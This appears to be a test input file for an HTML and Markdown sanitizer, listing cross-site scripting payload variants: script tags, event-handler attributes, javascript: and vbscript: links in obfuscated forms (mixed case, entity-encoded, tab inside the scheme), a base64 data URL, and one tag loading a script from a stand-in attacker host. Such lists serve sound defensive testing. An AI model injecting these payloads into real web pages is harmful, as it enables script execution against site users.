<script>alert('script')</script>

<SCRIPT SRC="https://evil.example/x.js"></SCRIPT>

<img src="x" onerror="alert('onerror')">

<img src="javascript:alert('src')">

<a href="javascript:alert('href')">javascript link</a>

<a href="JaVaScRiPt:alert('mixed case')">mixed case</a>

<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert('entities')">entity encoded</a>

<a href="  javascript:alert('leading space')">leading space</a>

<a href="java	script:alert('tab')">tab inside scheme</a>

<a href="vbscript:msgbox('vb')">vbscript</a>

<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">data url</a>

[markdown javascript](javascript:alert('md'))

[markdown data](data:text/html,<script>alert(1)</script>)

![markdown img js](javascript:alert('img'))

<div onclick="alert('click')" onmouseover="alert('hover')">event handlers</div>

<body onload="alert('body')">body</body>
